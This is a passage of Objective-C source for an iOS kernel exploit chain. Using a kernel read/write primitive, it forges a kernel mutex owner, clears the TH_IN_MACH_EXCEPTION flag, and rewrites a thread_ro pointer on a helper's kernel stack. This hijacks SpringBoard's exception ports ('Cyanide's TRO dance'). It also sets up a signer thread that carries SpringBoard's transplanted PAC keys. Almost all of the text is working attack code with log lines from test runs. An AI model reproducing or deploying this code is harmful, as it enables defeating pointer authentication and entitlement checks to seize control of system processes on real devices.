        @"high_modifier": [NSString stringWithFormat:@"0x%016llx", modifier],
        @"high_signed": [NSString stringWithFormat:@"0x%016llx", highSigned],
        @"high_low_bits_match": @(highLowMatch),
        @"high_pac_present": @(highPacPresent),
        @"pass": @(layoutSupported && pacPresent),
        @"error": errorString,
    };
}

static uint64_t RCBlendDiscriminator(uint32_t flags,
                                     uint64_t discriminator);

static BOOL RCSetThreadState(mach_port_t machThread, uint64_t kernelThread,
                             RCDuoThreadState *state, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    uint64_t options = 0;
    if (!RCReadSessionBegin(error, @"helper options")) return NO;
    BOOL optionsRead = RCRead64(kernelThread + o->thread_options, &options,
                                error, @"helper thread options");
    NSError *sessionError = nil;
    BOOL sessionEnded = RCReadSessionEnd(&sessionError, @"helper options");
    if (!optionsRead) return NO;
    if (!sessionEnded) {
        if (error) *error = sessionError;
        return NO;
    }
    uint64_t marked = options | RCThreadInMachException;
    if (!RCWrite64(kernelThread + o->thread_options, marked, error,
                   @"helper TH_IN_MACH_EXCEPTION")) return NO;
    kern_return_t kr = thread_set_state(machThread, ARM_THREAD_STATE64,
        (thread_state_t)state, ARM_THREAD_STATE64_COUNT);
    NSError *restoreError = nil;
    BOOL restored = RCWrite64(kernelThread + o->thread_options, options,
                              &restoreError, @"helper thread options restore");
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(33, [NSString stringWithFormat:
            @"thread_set_state failed: 0x%x", kr]);
        return NO;
    }
    if (!restored) {
        if (error) *error = restoreError;
        return NO;
    }
    return YES;
}

/*
 * exception_deliver() marks the target TH_IN_MACH_EXCEPTION before invoking a
 * state-style handler. thread_set_state_allowed() applies the
 * cross-process entitlement policy only while that bit is set.  Clearing it
 * immediately before the reply takes the normal no-entitlement exception
 * return path, where XNU authenticates the supplied user pointers and signs
 * the resulting arm_saved_state itself.  exception_deliver() clears the same
 * bit again after the reply, so restoring the pre-exception options qword is
 * also the kernel's eventual steady state.
 *
 * Keep the write last, drain the carrier, and reply immediately. No target
 * state read is needed here.
 */
static BOOL RCPrepareCrossProcessExceptionReply(
    uint64_t kernelThread, uint64_t originalOptions,
    NSString *phase, krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if (originalOptions & RCThreadInMachException) {
        if (error) *error = RCError(109,
            @"target was already handling a Mach exception before arming");
        return NO;
    }
    if (!RCWrite64(kernelThread + o->thread_options, originalOptions,
                   error, [phase stringByAppendingString:
                       @" TH_IN_MACH_EXCEPTION clear"]) ||
        !RCQuiesceTransport(180000, logger, error,
                            [@"state-reply-" stringByAppendingString:phase])) {
        return NO;
    }
    RCLog(logger,
        @"RC DUO STATE_REPLY phase=%@ policy=mach-exception-bit-clear options=0x%016llx",
        phase, originalOptions);
    return YES;
}

// The blocked helper stack contains the dummy thread_ro pointer and the Mach
// exception mask supplied by this process. Search a bounded frame area and
// require one matching pair. The app controls both values, so the result does
// not depend on a build-specific stack offset.
static BOOL RCFindTROStackSignature(uint64_t savedState, uint64_t kernelSP,
                                    uint64_t dummyTro, uint64_t masks,
                                    uint64_t *troSlot, uint64_t *maskSlot,
                                    NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    if (o->arm_kernel_saved_state_sp < 0x10) return NO;
    uint64_t rawFP = 0;
    if (!RCRead64(savedState + o->arm_kernel_saved_state_sp - 0x10,
                  &rawFP, error, @"TRO helper saved FP")) return NO;
    uint64_t fp = RCPointerForAccess(rawFP);
    for (unsigned frame = 0; frame < 16; ++frame) {
        if (!RCIsKernelPointer(fp) || fp <= kernelSP ||
            fp - kernelSP > 0x4000) break;
        uint64_t spill = fp - 0x48;
        uint64_t value = 0;
        if (!RCRead64(spill, &value, error,
                      @"TRO helper frame spill")) return NO;
        if (value == dummyTro) {
            uint64_t foundMask = 0;
            unsigned matches = 0;
            for (int32_t delta = -0x20; delta <= 0x20; delta += 8) {
                uint64_t address = spill + delta;
                if (address == spill) continue;
                uint64_t candidate = 0;
                if (!RCRead64(address, &candidate, error,
                              @"TRO helper frame mask")) return NO;
                if (candidate == masks) {
                    foundMask = address;
                    ++matches;
                }
            }
            if (matches == 1) {
                *troSlot = spill;
                *maskSlot = foundMask;
                return YES;
            }
            if (error) *error = RCError(52,
                @"TRO frame mask was missing or ambiguous");
            return NO;
        }
        uint64_t previous = 0;
        if (!RCRead64(fp, &previous, error,
                      @"TRO helper previous frame")) return NO;
        uint64_t next = RCPointerForAccess(previous);
        if (next <= fp) break;
        fp = next;
    }
    if (error) *error = RCError(52, @"TRO stack signature was not found");
    return NO;
}

/*
 * Kolbicz Cyanide's TRO dance.
 * XNU signs the exception-action pointer for the real thread; we never copy
 * the PAC-bound pointer between thread_ro allocations.
 */
static BOOL RCSetExceptionPortWithTRODance(
    uint64_t selfTask, uint64_t targetTask,
    uint64_t targetThread, uint64_t targetTro, uint32_t targetCtid,
    mach_port_t dummyThreadMach, uint64_t dummyThread, uint64_t dummyTro,
    exception_mask_t masks, mach_port_t exceptionPort,
    exception_behavior_t behavior, thread_state_flavor_t flavor,
    const RCDuoTROPostWakePlan *postWake,
    BOOL *actionsMayBeInstalled, BOOL *dummyMutexSafe,
    BOOL *helperReleased,
    krw_log_block_t logger, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    pthread_t helperPthread = NULL;
    mach_port_t helperMach = MACH_PORT_NULL;
    uint64_t helperThread = 0;
    pthread_t wakePthread = NULL;
    mach_port_t wakeMach = MACH_PORT_NULL;
    uint64_t wakeThread = 0;
    RCDuoMutexWakeContext *wakeContext = NULL;
    uint32_t ownerCtid = 0;
    BOOL helperResumed = NO;
    BOOL wakeThreadReleased = NO;
    BOOL dummyLocked = NO;
    BOOL readSessionOpen = NO;
    BOOL success = NO;

    if (actionsMayBeInstalled) *actionsMayBeInstalled = NO;
    if (dummyMutexSafe) *dummyMutexSafe = YES;
    if (helperReleased) *helperReleased = NO;

    void *setPorts = dlsym(RTLD_DEFAULT, "thread_set_exception_ports");
    if (!setPorts) {
        if (error) *error = RCError(47,
            @"missing thread_set_exception_ports symbol");
        goto cleanup;
    }
    atomic_store_explicit(&gRCDuoHelperExited, 0, memory_order_relaxed);
    atomic_store_explicit(&gRCDuoHelperResult, KERN_FAILURE,
                          memory_order_relaxed);
    int createError = pthread_create_suspended_np(
        &helperPthread, NULL, (void *(*)(void *))setPorts, NULL);
    if (createError != 0 || !helperPthread) {
        if (error) *error = RCError(48, [NSString stringWithFormat:
            @"TRO helper pthread_create_suspended_np failed: %d",
            createError]);
        goto cleanup;
    }
    helperMach = pthread_mach_thread_np(helperPthread);
    if (!MACH_PORT_VALID(helperMach) ||
        !RCReadSessionBegin(error, @"TRO helper resolution")) {
        goto cleanup;
    }
    readSessionOpen = YES;
    if (!RCResolvePortKobject(selfTask, helperMach, &helperThread, error))
        goto cleanup;
    if (!RCReadSessionEnd(error, @"TRO helper resolution")) goto cleanup;
    readSessionOpen = NO;
    uint64_t dummyMutex = 0;

    RCDuoThreadState state = {0};
    mach_msg_type_number_t count = ARM_THREAD_STATE64_COUNT;
    kern_return_t kr = thread_get_state(helperMach, ARM_THREAD_STATE64,
        (thread_state_t)&state, &count);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"TRO helper thread_get_state failed: 0x%x", kr]);
        goto cleanup;
    }
    // arm_thread_state64_set_*_fptr applies the state flag's user
    // diversifier and authenticates the source function pointer before
    // resigning it for the thread state. The old hand-built modifier did
    // neither: run 46 died at the helper PC with CODESIGNING Invalid Page.
    _Static_assert(sizeof(arm_thread_state64_t) == sizeof(RCDuoThreadState),
                   "unexpected public thread-state layout");
    arm_thread_state64_t signedState = {0};
    memcpy(&signedState, &state, sizeof(state));
    arm_thread_state64_set_pc_fptr(signedState, setPorts);
    arm_thread_state64_set_lr_fptr(signedState,
        (void (*)(void *))RCDuoHelperExitTrampoline);
    memcpy(&state, &signedState, sizeof(state));
    state.x[0] = dummyThreadMach;
    state.x[1] = masks;
    state.x[2] = exceptionPort;
    state.x[3] = behavior;
    state.x[4] = flavor;
    if (!RCSetThreadState(helperMach, helperThread, &state, error)) {
        goto cleanup;
    }
    RCLog(logger, @"RC DUO ARM HELPER prepared=0x%016llx dummy=0x%016llx",
          helperThread, dummyThread);
    if ([NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-helper-call-preflight"]) {
        // Exercise the signed helper invocation without forging a mutex
        // owner. This distinguishes a quick Mach return from a bad stack
        // offset in the later parked-helper test.
        kr = thread_resume(helperMach);
        if (kr != KERN_SUCCESS) {
            if (error) *error = RCError(81, [NSString stringWithFormat:
                @"helper preflight resume failed: 0x%x", kr]);
            goto cleanup;
        }
        helperResumed = YES;
        for (unsigned tick = 0; tick < 500; ++tick) {
            if (atomic_load_explicit(&gRCDuoHelperExited,
                                     memory_order_acquire)) break;
            usleep(10000);
        }
        int helperResult = atomic_load_explicit(&gRCDuoHelperResult,
                                               memory_order_relaxed);
        BOOL helperExited = atomic_load_explicit(&gRCDuoHelperExited,
                                                memory_order_acquire);
        if (helperReleased) *helperReleased = helperExited;
        RCLog(logger,
            @"RC DUO HELPER_CALL_PREFLIGHT exited=%d result=0x%x",
            helperExited, helperResult);
        success = helperExited && helperResult == KERN_SUCCESS;
        if (!success && error) *error = RCError(82,
            @"signed helper call did not return KERN_SUCCESS");
        goto cleanup;
    }
    wakeContext = calloc(1, sizeof(*wakeContext));
    if (!wakeContext) {
        if (error) *error = RCError(49,
            @"could not allocate dedicated mutex wake context");
        goto cleanup;
    }
    wakeContext->dummyThread = dummyThreadMach;
    wakeContext->exceptionPort = exceptionPort;
    int wakeCreateError = pthread_create(
        &wakePthread, NULL, RCDuoMutexWakeThread, wakeContext);
    if (wakeCreateError != 0 || !wakePthread) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"dedicated mutex wake pthread_create failed: %d",
            wakeCreateError]);
        goto cleanup;
    }
    for (unsigned tick = 0; tick < 200; ++tick) {
        if (atomic_load_explicit(&wakeContext->phase,
                                 memory_order_acquire) ==
            RCDuoMutexWakeReady) break;
        usleep(10000);
    }
    wakeMach = atomic_load_explicit(&wakeContext->threadPort,
                                    memory_order_acquire);
    if (!MACH_PORT_VALID(wakeMach) ||
        atomic_load_explicit(&wakeContext->phase, memory_order_acquire) !=
            RCDuoMutexWakeReady ||
        !RCReadSessionBegin(error, @"TRO wake resolution")) {
        if (error && !*error) *error = RCError(49,
            @"dedicated mutex wake thread did not become ready");
        goto cleanup;
    }
    readSessionOpen = YES;
    if (!RCResolvePortKobject(selfTask, wakeMach, &wakeThread, error) ||
        !RCRead32(wakeThread + o->thread_ctid, &ownerCtid, error,
                  @"dedicated mutex-wake owner ctid") ||
        !RCRead64(dummyThread + o->thread_mutex_lck_mtx_data,
                  &dummyMutex, error, @"initial dummy TRO mutex")) {
        if (error && !*error) *error = RCError(49,
            @"dedicated mutex wake thread did not become ready");
        goto cleanup;
    }
    if (!RCReadSessionEnd(error, @"TRO wake resolution")) goto cleanup;
    readSessionOpen = NO;
    if (ownerCtid == 0 || ownerCtid >= UINT32_C(0x40000000)) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"wake owner CTID 0x%x does not satisfy max-store ordering",
            ownerCtid]);
        goto cleanup;
    }
    if (dummyMutex != 0) {
        if (error) *error = RCError(49, [NSString stringWithFormat:
            @"dummy TRO mutex was not initially clear: 0x%016llx",
            dummyMutex]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO ARM owner=dedicated-wake-thread thread=0x%016llx ctid=0x%x rpc_thread_separated=1",
        wakeThread, ownerCtid);
    // Once the owner field may have changed, no Mach operation may target the
    // dummy until the ownerless handoff has been proved by readback. The
    // dedicated wake owner remains in a syscall-free user loop while the
    // controller receives the worker completion, then that same owner issues
    // the real lock/unlock wake. Run 64 proved that the receiving controller
    // thread itself cannot safely be the forged owner.
    if (dummyMutexSafe) *dummyMutexSafe = NO;
    RCLog(logger,
        @"RC DUO IO phase=owner-store state=begin address=0x%016llx owner=0x%x",
        dummyThread + o->thread_mutex_lck_mtx_data, ownerCtid);
    if (gRCDuoWorkerIO) {
        // The controller may be unable to issue a socket request while its
        // helper owns this lock. Queue every dependent read and write first.
        RCDuoTROPlan plan = {
            .helperThread = helperThread,
            .dummyThread = dummyThread,
            .dummyTro = dummyTro,
            .targetTro = targetTro,
            .masks = masks,
            .dummyMutex = dummyThread + o->thread_mutex_lck_mtx_data,
            .ownerCtid = ownerCtid,
            .behavior = behavior,
            .flavor = flavor,
        };
        if (postWake) plan.postWake = *postWake;
        if (!RCDuoWorkerIOTROBegin(gRCDuoWorkerIO, &plan, error))
            goto cleanup;
        RCLog(logger, @"RC DUO IO phase=owner-store state=done mode=queued-worker");
        kr = thread_resume(helperMach);
        if (kr != KERN_SUCCESS) {
            if (error) *error = RCError(50, [NSString stringWithFormat:
                @"TRO helper thread_resume failed: 0x%x", kr]);
            goto cleanup;
        }
        helperResumed = YES;
        RCDuoTROResult workerResult = {0};
        BOOL scriptPassed = RCDuoWorkerIOTROFinish(
            gRCDuoWorkerIO, &workerResult, error);
        BOOL ownerless = (workerResult.flags & RCDuoTROResultOwnerless) != 0;
        BOOL quiesced = (workerResult.flags & RCDuoTROResultQuiesced) != 0;
        if (!ownerless || !quiesced) goto cleanup;
        if (dummyMutexSafe) *dummyMutexSafe = YES;
        if (actionsMayBeInstalled)
            *actionsMayBeInstalled =
                (workerResult.flags & RCDuoTROResultRetargetAttempted) != 0;
        RCLog(logger,
            @"RC DUO ARM method=queued-worker-tro script_pass=%d flags=0x%x sp=0x%016llx slot=0x%016llx mask=0x%016llx port=0x%x",
            scriptPassed, workerResult.flags,
            workerResult.kernelSP, workerResult.troSlot,
            workerResult.savedMask, exceptionPort);
        // Waking the dummy also releases a helper whose stack signature did
        // not match. Its exception action then stays on the owned dummy. The
        // dedicated thread must perform this operation because it is also the
        // forged owner recorded as the turnstile inheritor.
        if (!RCDuoIssueMutexWake(wakeContext, &wakeThreadReleased,
                                 logger, error)) {
            if (dummyMutexSafe) *dummyMutexSafe = NO;
            goto cleanup;
        }
        unsigned waitTicks = 0;
        unsigned wakeRetries = 0;
        for (; waitTicks < 500; ++waitTicks) {
            if (atomic_load_explicit(&gRCDuoHelperExited,
                                     memory_order_acquire)) break;
            /* The exact ownerless store can land just before the blocked
             * helper finishes enqueuing on the mutex.  A successful first
             * zero-mask call then has no waiter to wake.  Once ownerless and
             * quiesced are proved above, repeat the same ordinary kernel
             * lock/unlock at one-second boundaries.  Never trigger the target
             * AST until the helper's real return trampoline reports success. */
            if (waitTicks != 0 && (waitTicks % 100) == 0 &&
                wakeRetries < 3) {
                ++wakeRetries;
                kern_return_t retryKR = thread_set_exception_ports(
                    dummyThreadMach, 0, exceptionPort, behavior, flavor);
                RCLog(logger,
                    @"RC DUO IO phase=helper-wake-retry attempt=%u result=0x%x",
                    wakeRetries, retryKR);
                if (retryKR != KERN_SUCCESS) break;
            }
            usleep(10000);
        }
        int helperResult = atomic_load_explicit(&gRCDuoHelperResult,
                                               memory_order_relaxed);
        BOOL helperExited = atomic_load_explicit(&gRCDuoHelperExited,
                                                memory_order_acquire);
        if (helperReleased) *helperReleased = helperExited;
        if (!helperExited || helperResult != KERN_SUCCESS) {
            if (error) *error = RCError(54, [NSString stringWithFormat:
                @"queued TRO helper failed to return: exited=%d result=0x%x wake_retries=%u",
                helperExited, helperResult, wakeRetries]);
            goto cleanup;
        }
        if (!scriptPassed) {
            RCLog(logger,
                @"RC DUO ARM RECOVERED helper_result=0x0 phase=%u flags=0x%x",
                workerResult.phase, workerResult.flags);
            goto cleanup;
        }
        if (postWake &&
            !RCDuoWorkerIOTROTrigger(gRCDuoWorkerIO, error)) {
            goto cleanup;
        }
        RCLog(logger,
            @"RC DUO ARM COMPLETE helper_result=0x0 mode=queued-worker wait_ms=%u post_wake_triggered=%d",
            waitTicks * 10, postWake != NULL);
        success = YES;
        goto cleanup;
    }
    if (!RCWriteMonotonicMax64(
            dummyThread + o->thread_mutex_lck_mtx_data, ownerCtid, error,
            @"dummy TRO lock owner")) goto cleanup;
    dummyLocked = YES;
    RCLog(logger, @"RC DUO IO phase=owner-store state=done");

    kr = thread_resume(helperMach);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(50, [NSString stringWithFormat:
            @"TRO helper thread_resume failed: 0x%x", kr]);
        goto cleanup;
    }
    helperResumed = YES;
    usleep(20000);

    uint64_t kstackAllocation = 0;
    uint64_t kernelSP = 0;
    uint64_t savedTro = 0;
    uint64_t savedMask = 0;
    RCLog(logger, @"RC DUO IO phase=helper-kstack state=begin");
    if (!RCReadPointer(helperThread + o->thread_machine_kstackptr,
                       &kstackAllocation, error, @"TRO helper kstack") ||
        !RCRead64(kstackAllocation + o->arm_kernel_saved_state_sp,
                  &kernelSP, error, @"TRO helper saved SP") ||
        !RCIsKernelPointer(kernelSP)) {
        if (error && !*error) *error = RCError(51,
            @"TRO helper saved SP was not a kernel pointer");
        goto cleanup;
    }
    RCLog(logger, @"RC DUO IO phase=helper-kstack state=done");
    kernelSP = RCPointerForAccess(kernelSP);
    RCLog(logger, @"RC DUO ARM PARKED kstack=0x%016llx sp=0x%016llx",
          kstackAllocation, kernelSP);
    uint64_t troSlot = 0;
    uint64_t maskSlot = 0;
    RCLog(logger,
        @"RC DUO IO phase=stack-signature state=begin mode=dynamic");
    if (!RCFindTROStackSignature(kstackAllocation, kernelSP, dummyTro, masks,
                                 &troSlot, &maskSlot, error) ||
        !RCRead64(troSlot, &savedTro, error, @"TRO helper saved X27") ||
        !RCRead64(maskSlot, &savedMask, error, @"TRO helper saved mask")) {
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO IO phase=stack-signature state=done tro=0x%016llx mask=0x%llx",
        savedTro, savedMask);
    if (savedTro != dummyTro || savedMask != (uint64_t)masks) {
        if (error) *error = RCError(52, [NSString stringWithFormat:
            @"TRO stack signature mismatch: tro=0x%016llx mask=0x%llx",
            savedTro, savedMask]);
        goto cleanup;
    }
    // The target is SpringBoard's oldest/list-head thread and its TRO owner,
    // task, predecessor, CTID, PAC keys, and injection fields were snapshotted
    // before this helper was created.  Do not re-read target objects while the
    // dummy mutex is forged: one Duo qword read expands to dozens of ANE model
    // loads, and run 9's three-read recheck starved watchdogd for 94 seconds.
    // Cyanide likewise consumes the captured TRO without dereferencing it after
    // the helper is parked.
    RCLog(logger,
        @"RC DUO IO phase=target-recheck state=skipped reason=prevalidated-oldest ctid=0x%x",
        targetCtid);
    RCLog(logger,
        @"RC DUO IO phase=retarget-exact state=begin slot=0x%016llx from=0x%016llx to=0x%016llx",
        troSlot, savedTro, targetTro);
    if (actionsMayBeInstalled) *actionsMayBeInstalled = YES;
    // The helper cannot consume saved X27 while it is blocked on the forged
    // mutex.  An exact qword store is therefore safe here and removes the
    // allocator-address ordering lottery imposed by H18's max carrier.
    if (!RCWrite64(troSlot, targetTro, error,
                   @"TRO helper stack retarget")) goto cleanup;
    RCLog(logger, @"RC DUO IO phase=retarget-exact state=issued");
    uint64_t retargetedTro = 0;
    RCLog(logger, @"RC DUO IO phase=retarget-readback state=begin");
    if (!RCRead64(troSlot, &retargetedTro, error,
                  @"TRO helper stack retarget readback") ||
        retargetedTro != targetTro) {
        if (error && !*error) *error = RCError(53, [NSString stringWithFormat:
            @"TRO retarget readback mismatch: got=0x%016llx expected=0x%016llx",
            retargetedTro, targetTro]);
        goto cleanup;
    }
    RCLog(logger,
        @"RC DUO IO phase=retarget-readback state=done value=0x%016llx",
        retargetedTro);
    success = YES;
    RCLog(logger,
        @"RC DUO ARM method=cyanide-tro slot=0x%016llx sp=0x%016llx mask=0x%llx port=0x%x",
        troSlot, kernelSP, (uint64_t)masks, exceptionPort);

cleanup:
    if (readSessionOpen) {
        NSError *sessionError = nil;
        if (!RCReadSessionEnd(&sessionError, @"TRO setup cleanup")) {
            success = NO;
            if (error && !*error) *error = sessionError;
        }
        readSessionOpen = NO;
    }
    if (dummyLocked) {
        NSError *unlockError = nil;
        uint64_t mutexAddress =
            dummyThread + o->thread_mutex_lck_mtx_data;
        uint64_t handoffValue = helperResumed
            ? UINT64_C(0x0000000040000000) : 0;
        BOOL handoffReady = YES;
        RCLog(logger,
            @"RC DUO IO phase=mutex-unlock state=begin address=0x%016llx",
            mutexAddress);
        if (helperResumed) {
            uint64_t liveMutex = 0;
            BOOL observedParkedState = NO;
            for (unsigned attempt = 1; attempt <= 3; ++attempt) {
                NSError *attemptError = nil;
                if (RCRead64(mutexAddress, &liveMutex, &attemptError,
                             @"dummy TRO live mutex")) {
                    uint32_t state = (uint32_t)liveMutex;
                    uint32_t owner = state & UINT32_C(0x0fffffff);
                    uint32_t flags = state & UINT32_C(0xf0000000);
                    uint32_t tails = (uint32_t)(liveMutex >> 32);
                    if (owner == ownerCtid &&
                        flags == UINT32_C(0x40000000) && tails == 0) {
                        observedParkedState = YES;
                        unlockError = nil;
                        break;
                    }
                    unlockError = RCError(54, [NSString stringWithFormat:
                        @"dummy TRO mutex was not parked safely: value=0x%016llx owner=0x%08x flags=0x%08x tails=0x%08x",
                        liveMutex, owner, flags, tails]);
                    RCLog(logger,
                        @"RC DUO IO phase=mutex-unlock state=retry attempt=%u value=0x%016llx owner=0x%08x flags=0x%08x tails=0x%08x",
                        attempt, liveMutex, owner, flags, tails);
                } else {
                    unlockError = attemptError;
                    RCLog(logger,
                        @"RC DUO IO phase=mutex-unlock state=retry attempt=%u error=%@",
                        attempt,
                        attemptError.localizedDescription ?: @"unknown");
                }
                usleep(20000);
            }
            if (!observedParkedState) {
                handoffReady = NO;
            } else {
                RCLog(logger,
                    @"RC DUO IO phase=mutex-unlock state=observed value=0x%016llx handoff=0x%016llx",
                    liveMutex, handoffValue);
            }
        }
        // The sleeping helper has set NEEDS_WAKEUP, so clearing its owner is a
        // numeric decrease and cannot use the H18 max carrier.  Cyanide uses a
        // 32-bit exact store here.  Our exact qword carrier transiently clears
        // the qword; it is used only after proving both MCS tails are zero and
        // while the sole helper is asleep on the turnstile.
        if (!handoffReady ||
            !RCWrite64(mutexAddress, handoffValue, &unlockError,
                       @"dummy TRO unlock")) {
            success = NO;
            handoffReady = NO;
            if (error && !*error) *error = unlockError;
        } else {
            uint64_t handoffReadback = 0;
            BOOL readbackMatches = NO;
            for (unsigned attempt = 1; attempt <= 3; ++attempt) {
                NSError *attemptError = nil;
                if (RCRead64(mutexAddress, &handoffReadback, &attemptError,
                             @"dummy TRO unlock readback") &&
                    handoffReadback == handoffValue) {
                    readbackMatches = YES;
                    unlockError = nil;
                    break;
                }
                unlockError = attemptError ?: RCError(54,
                    [NSString stringWithFormat:
                        @"dummy TRO handoff readback mismatch: got=0x%016llx expected=0x%016llx",
                        handoffReadback, handoffValue]);
                RCLog(logger,
                    @"RC DUO IO phase=mutex-unlock-readback state=retry attempt=%u value=0x%016llx error=%@",
                    attempt, handoffReadback,
                    unlockError.localizedDescription ?: @"unknown");
                usleep(20000);
            }
            if (!readbackMatches) {
                success = NO;
                if (error && !*error) *error = unlockError;
                handoffReady = NO;
            } else {
                if (dummyMutexSafe) *dummyMutexSafe = YES;
                RCLog(logger,
                    @"RC DUO IO phase=mutex-unlock state=issued value=0x%016llx",
                    handoffReadback);
            }
        }
        if (helperResumed && handoffReady &&
            !RCDuoIssueMutexWake(wakeContext, &wakeThreadReleased,
                                 logger, error)) {
            success = NO;
            if (dummyMutexSafe) *dummyMutexSafe = NO;
        }
        if (helperResumed && handoffReady) {
            RCLog(logger, @"RC DUO IO phase=helper-exit state=wait");
            unsigned waitTicks = 0;
            for (; waitTicks < 500; ++waitTicks) {
                if (atomic_load_explicit(&gRCDuoHelperExited,
                                         memory_order_acquire)) break;
                usleep(10000);
            }
            int helperResult = atomic_load_explicit(&gRCDuoHelperResult,
                                                    memory_order_relaxed);
            BOOL helperExited = atomic_load_explicit(&gRCDuoHelperExited,
                                                      memory_order_acquire);
            if (!helperExited) {
                success = NO;
                if (error && !*error) *error = RCError(54,
                    @"TRO helper did not return within 5 s after unlock");
            } else if (helperResult != KERN_SUCCESS) {
                success = NO;
                if (error && !*error) *error = RCError(54,
                    [NSString stringWithFormat:
                        @"thread_set_exception_ports returned 0x%x",
                        helperResult]);
            } else {
                RCLog(logger,
                    @"RC DUO IO phase=helper-exit state=done result=0x%x wait_ms=%u",
                    helperResult, waitTicks * 10);
            }
        }
        if (handoffReady && success) {
            // A successful helper return is the kernel's completion result.
            // Do not touch the captured TRO again until the target is parked
            // in our exception handler: threads_ro can disappear underneath
            // the multi-second ANE carrier even after an earlier validation.
            RCLog(logger, @"RC DUO ARM COMPLETE helper_result=0x0");
        }
        RCLog(logger, @"RC DUO ARM RELEASED success=%d mutex_safe=%d",
              success, dummyMutexSafe ? *dummyMutexSafe : 0);
    }
    if (helperResumed) {
        usleep(20000);
    } else if (helperPthread &&
               (!dummyMutexSafe || *dummyMutexSafe)) {
        pthread_cancel(helperPthread);
    }
    if (MACH_PORT_VALID(helperMach) &&
        (!dummyMutexSafe || *dummyMutexSafe)) {
        mach_port_deallocate(mach_task_self(), helperMach);
    }
    if (wakeContext) {
        int wakePhase = atomic_load_explicit(&wakeContext->phase,
                                             memory_order_acquire);
        BOOL wakeMayExit = !dummyMutexSafe || *dummyMutexSafe;
        if (wakeMayExit &&
            (wakePhase == RCDuoMutexWakeStarting ||
             wakePhase == RCDuoMutexWakeReady)) {
            atomic_store_explicit(&wakeContext->phase,
                                  RCDuoMutexWakeCancel,
                                  memory_order_release);
            for (unsigned tick = 0; tick < 200; ++tick) {
                wakePhase = atomic_load_explicit(&wakeContext->phase,
                                                 memory_order_acquire);
                if (wakePhase == RCDuoMutexWakeCancelled) break;
                usleep(10000);
            }
        }
        wakePhase = atomic_load_explicit(&wakeContext->phase,
                                         memory_order_acquire);
        if (wakePthread &&
            (wakePhase == RCDuoMutexWakeDone ||
             wakePhase == RCDuoMutexWakeCancelled)) {
            pthread_join(wakePthread, NULL);
            wakeThreadReleased = YES;
        }
        if (wakeThreadReleased) {
            if (MACH_PORT_VALID(wakeMach))
                mach_port_deallocate(mach_task_self(), wakeMach);
            free(wakeContext);
        } else if (wakePthread) {
            RCLog(logger,
                @"RC DUO CLEANUP wake_owner_quarantined=1 phase=%d reboot_required=1",
                wakePhase);
        } else {
            free(wakeContext);
        }
    }
    return success;
}

static BOOL RCPrepareCooperativePACSigner(uint64_t selfTask,
                                          uint64_t ropKey, uint64_t jopKey,
                                          RCDuoPACSigner *signer,
                                          NSError **error);
static BOOL RCExecuteCooperativePACSigner(RCDuoPACSigner *signer,
                                           uint64_t first,
                                           uint64_t firstModifier,
                                           uint64_t second,
                                           uint64_t secondModifier,
                                           uint64_t *signedFirst,
                                           uint64_t *signedSecond,
                                           NSError **error);
static BOOL RCExecuteCooperativePACSignerWithJOPHashes(
    RCDuoPACSigner *signer,
    uint64_t first, uint64_t firstModifier,
    uint64_t second, uint64_t secondModifier,
    const RCDuoJOPHashInputs *originalHashInputs,
    const RCDuoJOPHashInputs *redirectedHashInputs,
    uint64_t *signedFirst, uint64_t *signedSecond,
    uint64_t *originalJOPHash, uint64_t *redirectedJOPHash,
    NSError **error);

static void RCInitializePACSigner(RCDuoPACSigner *signer) {
    memset(signer, 0, sizeof(*signer));
    signer->thread = MACH_PORT_NULL;
    signer->exceptionPort = MACH_PORT_NULL;
}

static void RCDestroyPACSigner(RCDuoPACSigner *signer) {
    if (MACH_PORT_VALID(signer->thread)) {
        kern_return_t kr = thread_terminate(signer->thread);
        if (kr != KERN_SUCCESS) {
            /* The cooperative thread has SpringBoard's PAC keys. Do not ask
             * it to return through app-signed frames when termination is
             * denied. Demo first restores and closes the kernel socket, then
             * process exit reclaims this local thread without a user return. */
            fprintf(stderr,
                "RC DUO PAC cleanup retained=1 scope=local-process thread_terminate=0x%x\n",
                kr);
            return;
        }
        mach_port_deallocate(mach_task_self(), signer->thread);
    } else if (signer->cooperativeCreated) {
        fprintf(stderr,
            "RC DUO PAC cleanup retained=1 scope=local-process unpublished_thread=1\n");
        return;
    }
    RCDestroyPort(signer->exceptionPort);
    free(signer->stack);
    free(signer->cooperative);
    RCInitializePACSigner(signer);
}

/*
 * Prepare a fresh one-shot signer while the target is still running.  The
 * expensive kernel reads, PAC-key transplant, and key readbacks must all
 * happen before SpringBoard is parked.  TH_IN_MACH_EXCEPTION deliberately
 * remains set on the suspended helper so the one post-trap thread_set_state
 * call is Mach-only; RCExecutePACSigner restores the original option before
 * the helper is resumed.
 */
static BOOL RCPreparePACSigner(uint64_t selfTask,
                               uint64_t ropKey, uint64_t jopKey,
                               RCDuoPACSigner *signer, NSError **error) {
    const KRWDuoRemoteCallOffsets *o = &kKRWDuoRemoteCallOffsetsCurrent;
    RCInitializePACSigner(signer);
    if (![NSProcessInfo.processInfo.arguments
            containsObject:@"--rc-pac-signer-suspended-legacy"])
        return RCPrepareCooperativePACSigner(
            selfTask, ropKey, jopKey, signer, error);
    kern_return_t kr = thread_create(mach_task_self(), &signer->thread);
    if (kr != KERN_SUCCESS) {
        if (error) *error = RCError(34, @"PAC helper thread_create failed");
        return NO;
    }
    if (!RCResolvePortKobject(selfTask, signer->thread,
                              &signer->kernelThread, error)) {
        return NO;
    }
    signer->exceptionPort = RCCreateExceptionPort(error);
    if (!MACH_PORT_VALID(signer->exceptionPort)) return NO;
    kr = thread_set_exception_ports(signer->thread, EXC_MASK_BAD_ACCESS,
        signer->exceptionPort,
